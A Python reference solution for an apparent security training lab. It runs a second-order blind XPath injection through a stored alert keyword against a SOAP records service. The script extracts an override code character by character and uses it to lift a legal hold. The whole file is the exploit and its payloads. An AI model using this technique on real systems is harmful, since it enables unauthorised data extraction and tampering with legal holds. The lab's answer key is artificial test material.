#!/usr/bin/env python3
"""SOAP-INS-04 reference solution: record alerts, from a stored keyword to a lifted legal hold.

1. SOAP: the RecordsArchive WSDL (/soap/RecordsArchive?wsdl) declares GetMyAlerts (your alert keyword and how many
   legal hold notices mention it) and LiftHold(hold, overrideCode); /developers/soap mentions neither.
2. Page: /settings/alerts stores the alert keyword. It only checks the length.
3. SOAP, second-order blind: GetMyAlerts pastes the stored keyword into contains(subject,'…') and returns only the
   count. A keyword ~') or <condition> or (' gives every notice when the condition holds and none when it does not:
   the lift's override code is read one character at a time, storing a new keyword for each question.
4. SOAP: LiftHold(LH-2025-02, code), the hold of the former supplier contract dispute (/documents/archives),
   returns the release reference.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "SOAP-INS-04"
USERNAME = "jordan.reyes"
SERVICE = "/soap/RecordsArchive"
NS = "urn:nexacorp:records-centre:2012"
MATTER = "Former supplier contract dispute"
MAX_KEYWORD = 60
# Override codes use upper-case letters and digits; the rest only in case they ever differ.
ALPHABET = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789IO01abcdefghijklmnopqrstuvwxyz-_"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    """Bearer token for the SOAP service, a cookie session for the portal pages (redirects are not followed)."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.actions = {}
        self.csrf = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()),
                                                 NoRedirect)
        self.api = urllib.request.build_opener()
        self.calls = 0

    def http(self, method, path, body=None, headers=None, page=False):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        self.calls += 1
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def soap(self, operation, parts=()):
        accessors = "".join(f'<{name} xsi:type="xsd:string">{html.escape(text, quote=False)}</{name}>'
                            for name, text in parts)
        envelope = ('<?xml version="1.0" encoding="utf-8"?>'
                    '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" '
                    f'xmlns:arc="{NS}" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
                    'xmlns:xsd="http://www.w3.org/2001/XMLSchema">'
                    f"<soap:Body><arc:{operation}>{accessors}</arc:{operation}></soap:Body></soap:Envelope>")
        return self.http("POST", SERVICE, envelope, {"Content-Type": "text/xml; charset=utf-8",
                                                     "SOAPAction": f'"{self.actions[operation]}"',
                                                     "Authorization": f"Bearer {self.token}"})

    def save_keyword(self, keyword):
        """POST /settings/alerts. A redirect means saved; the form again means refused (with its message)."""
        form = urllib.parse.urlencode({"csrf_token": self.csrf, "keyword": keyword})
        status, text = self.http("POST", "/settings/alerts", form,
                                 {"Content-Type": "application/x-www-form-urlencoded"}, page=True)
        if status in (302, 303):
            return None
        error = re.search(r'class="alert alert-error">([^<]*)<', text)
        return html.unescape(error.group(1)) if error else f"HTTP {status}"

    def notices(self):
        status, reply = self.soap("GetMyAlerts")
        count = re.search(r"<(?:\w+:)?notices>(\d+)<", reply)
        return int(count.group(1)) if status == 200 and count else None


def element(text, name):
    m = re.search(rf"<(?:\w+:)?{name}(?:\s[^>]*)?>([^<]*)</(?:\w+:)?{name}>", text)
    return html.unescape(m.group(1)) if m else None


def fault(text):
    m = re.search(r"<faultstring>([^<]*)</faultstring>", text)
    return html.unescape(m.group(1)) if m else None


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)

    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)
    log(f"API token for {USERNAME}")

    # Step 1 (SOAP): the WSDL declares GetMyAlerts and LiftHold.
    status, wsdl = c.http("GET", SERVICE + "?wsdl")
    c.actions = dict((name, action) for action, name in re.findall(r'soapAction="([^"]*#(\w+))"', wsdl))
    if status != 200 or not {"GetMyAlerts", "LiftHold"} <= set(c.actions):
        finish(False, reason=f"the RecordsArchive WSDL does not declare GetMyAlerts (HTTP {status})")
    log(f"WSDL operations: {sorted(c.actions)}")

    # Step 2 (page): sign in to the portal; /settings/alerts stores the keyword GetMyAlerts reads back.
    status, text = c.http("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    status, text = c.http("POST", "/login", form, {"Content-Type": "application/x-www-form-urlencoded"}, page=True)
    if status not in (200, 302, 303) or 'name="password"' in text:
        finish(False, reason=f"portal sign-in failed (HTTP {status})")
    status, text = c.http("GET", "/settings/alerts", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if status != 200 or not csrf:
        finish(False, reason=f"/settings/alerts is not available (HTTP {status})")
    c.csrf = csrf.group(1)
    problem = c.save_keyword("Preservation notice")
    log(f"keyword 'Preservation notice': {problem or 'saved'}; GetMyAlerts counts {c.notices()} notices")

    # Step 3 (SOAP, second-order blind): the stored keyword closes contains(subject,'…') and asks a question.
    def ask(condition):
        keyword = f"~') or {condition} or ('"
        if len(keyword) > MAX_KEYWORD:
            finish(False, reason=f"keyword over {MAX_KEYWORD} characters: {keyword}")
        problem = c.save_keyword(keyword)
        if problem:
            finish(False, reason=f"the page refuses the keyword: {problem}")
        count = c.notices()
        if count is None:
            finish(False, reason="GetMyAlerts gives no count")
        return count > 0

    if not (ask("1=1") and not ask("1=2")):
        finish(False, reason="the alert count does not change with the stored keyword")
    log("the stored keyword is evaluated: the count flips with the condition")
    name = next((n for n in ("overrideCode", "override-code", "override") if ask(f"count(//@{n})=1")), None)
    if name is None:
        finish(False, reason="no override code attribute in the archive")
    length = next((n for n in range(1, 33) if ask(f"string-length(//@{name})={n}")), None)
    if not length:
        finish(False, reason="could not read the override code's length")
    log(f"//@{name}: {length} characters")
    code = ""
    for i in range(1, length + 1):
        found = next((ch for ch in ALPHABET if ask(f"substring(//@{name},{i},1)=('{ch}')")), None)
        if found is None:
            finish(False, reason=f"character {i} is outside the alphabet")
        code += found
        log(f"override code so far: {code}")
    c.save_keyword("Preservation notice")
    log(f"{c.calls} requests")

    # Step 4 (page, then SOAP): the hold of the former supplier contract dispute, lifted with the code.
    status, page = c.http("GET", "/documents/archives", page=True)
    hold = None
    for row in re.findall(r"<tr>(.*?)</tr>", page, re.S):
        ref = re.search(r'href="/documents/archives/(LH-[\w-]+)"', row)
        if ref and MATTER.lower() in html.unescape(row).lower():
            hold = ref.group(1)
    if not hold:
        finish(False, reason=f"no legal hold for {MATTER} on /documents/archives (HTTP {status})")
    status, reply = c.soap("LiftHold", [("hold", hold), ("overrideCode", code)])
    reference = element(reply, "releaseReference")
    if status != 200 or not reference:
        finish(False, reason=f"LiftHold refused the code (HTTP {status}: {fault(reply)})")
    finish(True, hold=hold, override_code=code, release_reference=reference)


if __name__ == "__main__":
    main()
